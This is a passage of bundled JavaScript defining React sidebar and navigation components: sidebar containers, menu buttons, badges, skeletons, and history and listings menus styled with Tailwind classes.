    var _param_side = _param.side, side = _param_side === void 0 ? "left" : _param_side, _param_variant = _param.variant, variant = _param_variant === void 0 ? "sidebar" : _param_variant, _param_collapsible = _param.collapsible, collapsible = _param_collapsible === void 0 ? "offcanvas" : _param_collapsible, className = _param.className, children = _param.children, props = _object_without_properties(_param, [
        "side",
        "variant",
        "collapsible",
        "className",
        "children"
    ]);
    var _useSidebar = useSidebar(), isMobile = _useSidebar.isMobile, state = _useSidebar.state, openMobile = _useSidebar.openMobile, setOpenMobile = _useSidebar.setOpenMobile;
    if (collapsible === "none") {
        return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread_props(_object_spread({
            className: cn("flex h-full w-[--sidebar-width] flex-col bg-sidebar text-sidebar-foreground", className),
            ref: ref
        }, props), {
            children: children
        }));
    }
    if (isMobile) {
        return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Sheet, _object_spread_props(_object_spread({
            open: openMobile,
            onOpenChange: setOpenMobile
        }, props), {
            children: /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)(SheetContent, {
                "data-sidebar": "sidebar",
                "data-mobile": "true",
                className: "w-[--sidebar-width] bg-sidebar p-0 text-sidebar-foreground [&>button]:hidden",
                style: {
                    "--sidebar-width": SIDEBAR_WIDTH_MOBILE
                },
                side: side,
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)(SheetHeader, {
                        className: "sr-only",
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(SheetTitle, {
                                children: "Sidebar"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(SheetDescription, {
                                children: "Displays the mobile sidebar."
                            })
                        ]
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", {
                        className: "flex h-full w-full flex-col",
                        children: children
                    })
                ]
            })
        }));
    }
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)("div", {
        ref: ref,
        className: "group peer hidden text-sidebar-foreground md:block",
        "data-state": state,
        "data-collapsible": state === "collapsed" ? collapsible : "",
        "data-variant": variant,
        "data-side": side,
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", {
                className: cn("relative w-[--sidebar-width] bg-transparent transition-[width] duration-200 ease-linear", "group-data-[collapsible=offcanvas]:w-0", "group-data-[side=right]:rotate-180", variant === "floating" || variant === "inset" ? "group-data-[collapsible=icon]:w-[calc(var(--sidebar-width-icon)_+_theme(spacing.4))]" : "group-data-[collapsible=icon]:w-[--sidebar-width-icon]")
            }),
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread_props(_object_spread({
                className: cn("fixed inset-y-0 z-10 hidden h-svh w-[--sidebar-width] transition-[left,right,width] duration-200 ease-linear md:flex", side === "left" ? "left-0 group-data-[collapsible=offcanvas]:left-[calc(var(--sidebar-width)*-1)]" : "right-0 group-data-[collapsible=offcanvas]:right-[calc(var(--sidebar-width)*-1)]", // Adjust the padding for floating and inset variants.
                variant === "floating" || variant === "inset" ? "p-2 group-data-[collapsible=icon]:w-[calc(var(--sidebar-width-icon)_+_theme(spacing.4)_+2px)]" : "group-data-[collapsible=icon]:w-[--sidebar-width-icon] group-data-[side=left]:border-r group-data-[side=right]:border-l", className)
            }, props), {
                children: /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", {
                    "data-sidebar": "sidebar",
                    className: "flex h-full w-full flex-col bg-sidebar group-data-[variant=floating]:rounded-lg group-data-[variant=floating]:border group-data-[variant=floating]:border-sidebar-border group-data-[variant=floating]:shadow",
                    children: children
                })
            }))
        ]
    });
});
Sidebar.displayName = "Sidebar";
var SidebarTrigger = React9.forwardRef(function(_param, ref) {
    var className = _param.className, onClick = _param.onClick, props = _object_without_properties(_param, [
        "className",
        "onClick"
    ]);
    var toggleSidebar = useSidebar().toggleSidebar;
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)(Button, _object_spread_props(_object_spread({
        ref: ref,
        "data-sidebar": "trigger",
        variant: "ghost",
        size: "icon",
        className: cn("h-7 w-7", className),
        onClick: function(event) {
            onClick === null || onClick === void 0 ? void 0 : onClick(event);
            toggleSidebar();
        }
    }, props), {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(import_react_icons.ViewVerticalIcon, {}),
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("span", {
                className: "sr-only",
                children: "Toggle Sidebar"
            })
        ]
    }));
});
SidebarTrigger.displayName = "SidebarTrigger";
var SidebarRail = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    var toggleSidebar = useSidebar().toggleSidebar;
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("button", _object_spread({
        ref: ref,
        "data-sidebar": "rail",
        "aria-label": "Toggle Sidebar",
        tabIndex: -1,
        onClick: toggleSidebar,
        title: "Toggle Sidebar",
        className: cn("absolute inset-y-0 z-20 hidden w-4 -translate-x-1/2 transition-all ease-linear after:absolute after:inset-y-0 after:left-1/2 after:w-[2px] hover:after:bg-sidebar-border group-data-[side=left]:-right-4 group-data-[side=right]:left-0 sm:flex", "[[data-side=left]_&]:cursor-w-resize [[data-side=right]_&]:cursor-e-resize", "[[data-side=left][data-state=collapsed]_&]:cursor-e-resize [[data-side=right][data-state=collapsed]_&]:cursor-w-resize", "group-data-[collapsible=offcanvas]:translate-x-0 group-data-[collapsible=offcanvas]:after:left-full group-data-[collapsible=offcanvas]:hover:bg-sidebar", "[[data-side=left][data-collapsible=offcanvas]_&]:-right-2", "[[data-side=right][data-collapsible=offcanvas]_&]:-left-2", className)
    }, props));
});
SidebarRail.displayName = "SidebarRail";
var SidebarInset = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("main", _object_spread({
        ref: ref,
        className: cn("relative flex w-full flex-1 flex-col bg-background", "md:peer-data-[variant=inset]:m-2 md:peer-data-[state=collapsed]:peer-data-[variant=inset]:ml-2 md:peer-data-[variant=inset]:ml-0 md:peer-data-[variant=inset]:rounded-xl md:peer-data-[variant=inset]:shadow", className)
    }, props));
});
SidebarInset.displayName = "SidebarInset";
var SidebarInput = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Input, _object_spread({
        ref: ref,
        "data-sidebar": "input",
        className: cn("h-8 w-full bg-background shadow-none focus-visible:ring-2 focus-visible:ring-sidebar-ring", className)
    }, props));
});
SidebarInput.displayName = "SidebarInput";
var SidebarHeader = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "header",
        className: cn("flex flex-col gap-2 p-2", className)
    }, props));
});
SidebarHeader.displayName = "SidebarHeader";
var SidebarFooter = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "footer",
        className: cn("flex flex-col gap-2 p-2", className)
    }, props));
});
SidebarFooter.displayName = "SidebarFooter";
var SidebarSeparator = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Separator2, _object_spread({
        ref: ref,
        "data-sidebar": "separator",
        className: cn("mx-2 w-auto bg-sidebar-border", className)
    }, props));
});
SidebarSeparator.displayName = "SidebarSeparator";
var SidebarContent = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "content",
        className: cn("flex min-h-0 flex-1 flex-col gap-2 overflow-auto group-data-[collapsible=icon]:overflow-hidden", className)
    }, props));
});
SidebarContent.displayName = "SidebarContent";
var SidebarGroup = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "group",
        className: cn("relative flex w-full min-w-0 flex-col p-2", className)
    }, props));
});
SidebarGroup.displayName = "SidebarGroup";
var SidebarGroupLabel = React9.forwardRef(function(_param, ref) {
    var className = _param.className, _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, props = _object_without_properties(_param, [
        "className",
        "asChild"
    ]);
    var Comp = asChild ? import_react_slot2.Slot : "div";
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Comp, _object_spread({
        ref: ref,
        "data-sidebar": "group-label",
        className: cn("flex h-8 shrink-0 items-center rounded-md px-2 text-xs font-medium text-sidebar-foreground/70 outline-none ring-sidebar-ring transition-[margin,opacity] duration-200 ease-linear focus-visible:ring-2 [&>svg]:size-4 [&>svg]:shrink-0", "group-data-[collapsible=icon]:-mt-8 group-data-[collapsible=icon]:opacity-0", className)
    }, props));
});
SidebarGroupLabel.displayName = "SidebarGroupLabel";
var SidebarGroupAction = React9.forwardRef(function(_param, ref) {
    var className = _param.className, _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, props = _object_without_properties(_param, [
        "className",
        "asChild"
    ]);
    var Comp = asChild ? import_react_slot2.Slot : "button";
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Comp, _object_spread({
        ref: ref,
        "data-sidebar": "group-action",
        className: cn("absolute right-3 top-3.5 flex aspect-square w-5 items-center justify-center rounded-md p-0 text-sidebar-foreground outline-none ring-sidebar-ring transition-transform hover:bg-sidebar-accent hover:text-sidebar-accent-foreground focus-visible:ring-2 [&>svg]:size-4 [&>svg]:shrink-0", // Increases the hit area of the button on mobile.
        "after:absolute after:-inset-2 after:md:hidden", "group-data-[collapsible=icon]:hidden", className)
    }, props));
});
SidebarGroupAction.displayName = "SidebarGroupAction";
var SidebarGroupContent = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "group-content",
        className: cn("w-full text-sm", className)
    }, props));
});
SidebarGroupContent.displayName = "SidebarGroupContent";
var SidebarMenu = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("ul", _object_spread({
        ref: ref,
        "data-sidebar": "menu",
        className: cn("flex w-full min-w-0 flex-col gap-1", className)
    }, props));
});
SidebarMenu.displayName = "SidebarMenu";
var SidebarMenuItem = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("li", _object_spread({
        ref: ref,
        "data-sidebar": "menu-item",
        className: cn("group/menu-item relative", className)
    }, props));
});
SidebarMenuItem.displayName = "SidebarMenuItem";
var sidebarMenuButtonVariants = (0, import_class_variance_authority3.cva)("peer/menu-button flex w-full items-center gap-2 overflow-hidden rounded-md p-2 text-left text-sm outline-none ring-sidebar-ring transition-[width,height,padding] hover:bg-sidebar-accent hover:text-sidebar-accent-foreground focus-visible:ring-2 active:bg-sidebar-accent active:text-sidebar-accent-foreground disabled:pointer-events-none disabled:opacity-50 group-has-[[data-sidebar=menu-action]]/menu-item:pr-8 aria-disabled:pointer-events-none aria-disabled:opacity-50 data-[active=true]:bg-sidebar-accent data-[active=true]:font-medium data-[active=true]:text-sidebar-accent-foreground data-[state=open]:hover:bg-sidebar-accent data-[state=open]:hover:text-sidebar-accent-foreground group-data-[collapsible=icon]:!size-8 group-data-[collapsible=icon]:!p-2 [&>span:last-child]:truncate [&>svg]:size-4 [&>svg]:shrink-0", {
    variants: {
        variant: {
            default: "hover:bg-sidebar-accent hover:text-sidebar-accent-foreground",
            outline: "bg-background shadow-[0_0_0_1px_hsl(var(--sidebar-border))] hover:bg-sidebar-accent hover:text-sidebar-accent-foreground hover:shadow-[0_0_0_1px_hsl(var(--sidebar-accent))]"
        },
        size: {
            default: "h-8 text-sm",
            sm: "h-7 text-xs",
            lg: "h-12 text-sm group-data-[collapsible=icon]:!p-0"
        }
    },
    defaultVariants: {
        variant: "default",
        size: "default"
    }
});
var SidebarMenuButton = React9.forwardRef(function(_param, ref) {
    var _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, _param_isActive = _param.isActive, isActive = _param_isActive === void 0 ? false : _param_isActive, _param_variant = _param.variant, variant = _param_variant === void 0 ? "default" : _param_variant, _param_size = _param.size, size = _param_size === void 0 ? "default" : _param_size, tooltip = _param.tooltip, className = _param.className, props = _object_without_properties(_param, [
        "asChild",
        "isActive",
        "variant",
        "size",
        "tooltip",
        "className"
    ]);
    var Comp = asChild ? import_react_slot2.Slot : "button";
    var _useSidebar = useSidebar(), isMobile = _useSidebar.isMobile, state = _useSidebar.state;
    var button = /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Comp, _object_spread({
        ref: ref,
        "data-sidebar": "menu-button",
        "data-size": size,
        "data-active": isActive,
        className: cn(sidebarMenuButtonVariants({
            variant: variant,
            size: size
        }), className)
    }, props));
    if (!tooltip) {
        return button;
    }
    if (typeof tooltip === "string") {
        tooltip = {
            children: tooltip
        };
    }
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)(Tooltip, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(TooltipTrigger, {
                asChild: true,
                children: button
            }),
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(TooltipContent, _object_spread({
                side: "right",
                align: "center",
                hidden: state !== "collapsed" || isMobile
            }, tooltip))
        ]
    });
});
SidebarMenuButton.displayName = "SidebarMenuButton";
var SidebarMenuAction = React9.forwardRef(function(_param, ref) {
    var className = _param.className, _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, _param_showOnHover = _param.showOnHover, showOnHover = _param_showOnHover === void 0 ? false : _param_showOnHover, props = _object_without_properties(_param, [
        "className",
        "asChild",
        "showOnHover"
    ]);
    var Comp = asChild ? import_react_slot2.Slot : "button";
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Comp, _object_spread({
        ref: ref,
        "data-sidebar": "menu-action",
        className: cn("absolute right-1 top-1.5 flex aspect-square w-5 items-center justify-center rounded-md p-0 text-sidebar-foreground outline-none ring-sidebar-ring transition-transform hover:bg-sidebar-accent hover:text-sidebar-accent-foreground focus-visible:ring-2 peer-hover/menu-button:text-sidebar-accent-foreground [&>svg]:size-4 [&>svg]:shrink-0", // Increases the hit area of the button on mobile.
        "after:absolute after:-inset-2 after:md:hidden", "peer-data-[size=sm]/menu-button:top-1", "peer-data-[size=default]/menu-button:top-1.5", "peer-data-[size=lg]/menu-button:top-2.5", "group-data-[collapsible=icon]:hidden", showOnHover && "group-focus-within/menu-item:opacity-100 group-hover/menu-item:opacity-100 data-[state=open]:opacity-100 peer-data-[active=true]/menu-button:text-sidebar-accent-foreground md:opacity-0", className)
    }, props));
});
SidebarMenuAction.displayName = "SidebarMenuAction";
var SidebarMenuBadge = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread({
        ref: ref,
        "data-sidebar": "menu-badge",
        className: cn("pointer-events-none absolute right-1 flex h-5 min-w-5 select-none items-center justify-center rounded-md px-1 text-xs font-medium tabular-nums text-sidebar-foreground", "peer-hover/menu-button:text-sidebar-accent-foreground peer-data-[active=true]/menu-button:text-sidebar-accent-foreground", "peer-data-[size=sm]/menu-button:top-1", "peer-data-[size=default]/menu-button:top-1.5", "peer-data-[size=lg]/menu-button:top-2.5", "group-data-[collapsible=icon]:hidden", className)
    }, props));
});
SidebarMenuBadge.displayName = "SidebarMenuBadge";
var SidebarMenuSkeleton = React9.forwardRef(function(_param, ref) {
    var className = _param.className, _param_showIcon = _param.showIcon, showIcon = _param_showIcon === void 0 ? false : _param_showIcon, props = _object_without_properties(_param, [
        "className",
        "showIcon"
    ]);
    var width = React9.useMemo(function() {
        return "".concat(Math.floor(Math.random() * 40) + 50, "%");
    }, []);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsxs)("div", _object_spread_props(_object_spread({
        ref: ref,
        "data-sidebar": "menu-skeleton",
        className: cn("flex h-8 items-center gap-2 rounded-md px-2", className)
    }, props), {
        children: [
            showIcon && /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Skeleton, {
                className: "size-4 rounded-md",
                "data-sidebar": "menu-skeleton-icon"
            }),
            /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Skeleton, {
                className: "h-4 max-w-[--skeleton-width] flex-1",
                "data-sidebar": "menu-skeleton-text",
                style: {
                    "--skeleton-width": width
                }
            })
        ]
    }));
});
SidebarMenuSkeleton.displayName = "SidebarMenuSkeleton";
var SidebarMenuSub = React9.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("ul", _object_spread({
        ref: ref,
        "data-sidebar": "menu-sub",
        className: cn("mx-3.5 flex min-w-0 translate-x-px flex-col gap-1 border-l border-sidebar-border px-2.5 py-0.5", "group-data-[collapsible=icon]:hidden", className)
    }, props));
});
SidebarMenuSub.displayName = "SidebarMenuSub";
var SidebarMenuSubItem = React9.forwardRef(function(_param, ref) {
    var props = _extends({}, _object_destructuring_empty(_param));
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("li", _object_spread({
        ref: ref
    }, props));
});
SidebarMenuSubItem.displayName = "SidebarMenuSubItem";
var SidebarMenuSubButton = React9.forwardRef(function(_param, ref) {
    var _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, _param_size = _param.size, size = _param_size === void 0 ? "md" : _param_size, isActive = _param.isActive, className = _param.className, props = _object_without_properties(_param, [
        "asChild",
        "size",
        "isActive",
        "className"
    ]);
    var Comp = asChild ? import_react_slot2.Slot : "a";
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(Comp, _object_spread({
        ref: ref,
        "data-sidebar": "menu-sub-button",
        "data-size": size,
        "data-active": isActive,
        className: cn("flex h-7 min-w-0 -translate-x-px items-center gap-2 overflow-hidden rounded-md px-2 text-sidebar-foreground outline-none ring-sidebar-ring hover:bg-sidebar-accent hover:text-sidebar-accent-foreground focus-visible:ring-2 active:bg-sidebar-accent active:text-sidebar-accent-foreground disabled:pointer-events-none disabled:opacity-50 aria-disabled:pointer-events-none aria-disabled:opacity-50 [&>span:last-child]:truncate [&>svg]:size-4 [&>svg]:shrink-0 [&>svg]:text-sidebar-accent-foreground", "data-[active=true]:bg-sidebar-accent data-[active=true]:text-sidebar-accent-foreground", size === "sm" && "text-xs", size === "md" && "text-sm", "group-data-[collapsible=icon]:hidden", className)
    }, props));
});
SidebarMenuSubButton.displayName = "SidebarMenuSubButton";
// src/components/sidebar/nav-main.tsx
var import_jsx_runtime12 = require("react/jsx-runtime");
function NavMain(param) {
    var items = param.items, maxItems = param.maxItems;
    var displayItems = maxItems ? items.slice(0, maxItems) : items;
    return /* @__PURE__ */ (0, import_jsx_runtime12.jsx)(SidebarMenu, {
        children: displayItems.map(function(item) {
            return /* @__PURE__ */ (0, import_jsx_runtime12.jsx)(SidebarMenuItem, {
                children: /* @__PURE__ */ (0, import_jsx_runtime12.jsx)(SidebarMenuButton, {
                    asChild: true,
                    isActive: item.isActive,
                    className: "py-1.5",
                    children: /* @__PURE__ */ (0, import_jsx_runtime12.jsxs)("a", {
                        href: item.url,
                        title: item.title,
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime12.jsx)(item.icon, {
                                className: "h-4 w-4"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime12.jsx)("span", {
                                className: "truncate",
                                children: item.title
                            })
                        ]
                    })
                })
            }, item.title);
        })
    });
}
// src/components/sidebar/nav-secondary.tsx
var import_jsx_runtime13 = require("react/jsx-runtime");
function NavSecondary(_param) {
    var items = _param.items, maxItems = _param.maxItems, props = _object_without_properties(_param, [
        "items",
        "maxItems"
    ]);
    var displayItems = maxItems ? items.slice(0, maxItems) : items;
    return /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(SidebarGroup, _object_spread_props(_object_spread({}, props), {
        children: /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(SidebarGroupContent, {
            children: /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(SidebarMenu, {
                children: displayItems.map(function(item) {
                    return /* @__PURE__ */ (0, import_jsx_runtime13.jsxs)(SidebarMenuItem, {
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(SidebarMenuButton, {
                                asChild: true,
                                className: "py-1.5",
                                children: /* @__PURE__ */ (0, import_jsx_runtime13.jsxs)("a", {
                                    href: item.url,
                                    title: item.title,
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(item.icon, {
                                            className: "h-4 w-4"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime13.jsx)("span", {
                                            className: "truncate",
                                            children: item.title
                                        })
                                    ]
                                })
                            }),
                            item.badge && /* @__PURE__ */ (0, import_jsx_runtime13.jsx)(SidebarMenuBadge, {
                                children: item.badge
                            })
                        ]
                    }, item.title);
                })
            })
        })
    }));
}
// src/components/sidebar/nav-history.tsx
var import_lucide_react5 = require("lucide-react");
var import_react_icons2 = require("@radix-ui/react-icons");
var import_jsx_runtime14 = require("react/jsx-runtime");
function NavHistory(param) {
    var history = param.history, _param_maxItems = param.maxItems, maxItems = _param_maxItems === void 0 ? 5 : _param_maxItems;
    var isMobile = useSidebar().isMobile;
    var displayHistory = history.slice(0, maxItems);
    var remainingCount = Math.max(0, history.length - maxItems);
    return /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarGroup, {
        className: "group-data-[collapsible=icon]:hidden",
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarGroupLabel, {
                className: "flex justify-between items-center",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                        children: "History"
                    }),
                    remainingCount > 0 && /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)("span", {
                        className: "text-xs text-muted-foreground",
                        children: [
                            history.length,
                            " items"
                        ]
                    })
                ]
            }),
            /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarMenu, {
                children: [
                    displayHistory.map(function(item) {
                        return /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarMenuItem, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(SidebarMenuButton, {
                                    asChild: true,
                                    className: "py-1.5",
                                    children: /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)("a", {
                                        href: item.url,
                                        title: item.name,
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                className: "truncate",
                                                children: item.name
                                            }),
                                            item.date && /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                className: "ml-auto text-xs text-muted-foreground hidden sm:inline-block",
                                                children: item.date
                                            })
                                        ]
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenu, {
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(DropdownMenuTrigger, {
                                            asChild: true,
                                            children: /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarMenuAction, {
                                                showOnHover: true,
                                                children: [
                                                    /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_react_icons2.DotsHorizontalIcon, {}),
                                                    /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                        className: "sr-only",
                                                        children: "More"
                                                    })
                                                ]
                                            })
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenuContent, {
                                            className: "w-56 rounded-lg",
                                            side: isMobile ? "bottom" : "right",
                                            align: isMobile ? "end" : "start",
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenuItem, {
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_lucide_react5.Clock, {
                                                            className: "text-muted-foreground"
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                            children: "Remove from History"
                                                        })
                                                    ]
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(DropdownMenuSeparator, {}),
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenuItem, {
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_lucide_react5.Link, {
                                                            className: "text-muted-foreground"
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                            children: "Copy Link"
                                                        })
                                                    ]
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenuItem, {
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_lucide_react5.ArrowUpRight, {
                                                            className: "text-muted-foreground"
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                            children: "Open in New Tab"
                                                        })
                                                    ]
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(DropdownMenuSeparator, {}),
                                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(DropdownMenuItem, {
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_lucide_react5.Trash2, {
                                                            className: "text-muted-foreground"
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime14.jsx)("span", {
                                                            children: "Delete"
                                                        })
                                                    ]
                                                })
                                            ]
                                        })
                                    ]
                                })
                            ]
                        }, item.name);
                    }),
                    remainingCount > 0 && /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(SidebarMenuItem, {
                        children: /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)(SidebarMenuButton, {
                            className: "text-sidebar-foreground/70 py-1.5",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime14.jsx)(import_lucide_react5.ChevronRight, {
                                    className: "h-3.5 w-3.5 mr-2"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime14.jsxs)("span", {
                                    children: [
                                        "View ",
                                        remainingCount,
                                        " more"
                                    ]
                                })
                            ]
                        })
                    })
                ]
            })
        ]
    });
}
// src/components/ui/collapsible.tsx
var CollapsiblePrimitive = __toESM(require("@radix-ui/react-collapsible"));
var Collapsible = CollapsiblePrimitive.Root;
var CollapsibleTrigger2 = CollapsiblePrimitive.CollapsibleTrigger;
var CollapsibleContent2 = CollapsiblePrimitive.CollapsibleContent;
// src/components/sidebar/nav-listings.tsx
var import_react_icons3 = require("@radix-ui/react-icons");
var import_lucide_react6 = require("lucide-react");
var import_react3 = require("react");
var import_jsx_runtime15 = require("react/jsx-runtime");
function NavListings(param) {
    var listings = param.listings, _param_maxCategories = param.maxCategories, maxCategories = _param_maxCategories === void 0 ? 3 : _param_maxCategories, _param_maxPropertiesPerCategory = param.maxPropertiesPerCategory, maxPropertiesPerCategory = _param_maxPropertiesPerCategory === void 0 ? 3 : _param_maxPropertiesPerCategory;
    var _ref = _sliced_to_array((0, import_react3.useState)([]), 2), expandedCategories = _ref[0], setExpandedCategories = _ref[1];
    var toggleCategory = function(categoryName) {
        setExpandedCategories(function(prev) {
            return prev.includes(categoryName) ? prev.filter(function(name) {
                return name !== categoryName;
            }) : _to_consumable_array(prev).concat([
                categoryName
            ]);
        });
    };
    var displayListings = listings.slice(0, maxCategories);
    var remainingCategories = Math.max(0, listings.length - maxCategories);
    return /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarGroup, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarGroupLabel, {
                className: "flex justify-between items-center",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime15.jsx)("span", {
                        children: "Listings"
                    }),
                    remainingCategories > 0 && /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)("span", {
                        className: "text-xs text-muted-foreground",
                        children: [
                            listings.length,
                            " categories"
                        ]
                    })
                ]
            }),
            /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarGroupContent, {
                children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarMenu, {
                    children: [
                        displayListings.map(function(category) {
                            return /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(Collapsible, {
                                open: expandedCategories.includes(category.name),
                                children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarMenuItem, {
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuButton, {
                                            asChild: true,
                                            className: "py-1.5",
                                            onClick: function() {
                                                return toggleCategory(category.name);
                                            },
                                            children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)("a", {
                                                href: "#",
                                                children: [
                                                    category.icon || /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(import_lucide_react6.Building, {
                                                        className: "h-3.5 w-3.5 mr-2 text-muted-foreground"
                                                    }),
                                                    /* @__PURE__ */ (0, import_jsx_runtime15.jsx)("span", {
